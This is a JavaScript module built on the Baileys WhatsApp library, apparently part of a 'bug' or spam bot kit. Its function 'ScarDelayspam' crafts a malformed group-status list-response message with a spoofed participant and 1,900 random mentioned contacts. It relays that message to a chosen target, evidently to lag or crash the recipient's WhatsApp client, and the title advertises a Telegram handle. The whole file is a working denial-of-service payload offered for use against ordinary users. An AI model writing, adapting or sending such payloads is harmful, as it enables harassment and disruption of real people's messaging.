'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function ScarDelayspam(foxspam, target, ptcp = true) {
  const msg = generateWAMessageFromContent(
    target, 
    {
      groupStatusMessageV2: {
        message: {
          listResponseMessage: {
            title: "🩸⃟꙰  ⍣᳟Telegram: @AGGS9",
            listType: 4,
            singleSelectReply: {
              selectedRowId: "\×10",
            },
            contextInfo: {
              participant: "0@s.whatsapp.net",
              mentionedJid: [
                "131338822@s.whatsapp.net",
                ...Array.from(
                  { length: 1900 },
                  () => "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                )
              ]
            }
          }
        }
      }
    }, 
    {}
  );
  
  await foxspam.relayMessage(target, msg.message, {
    messageId: msg.key.id,
    participant: { jid: target }
  });
}

module.exports = { ScarDelayspam: ScarDelayspam };
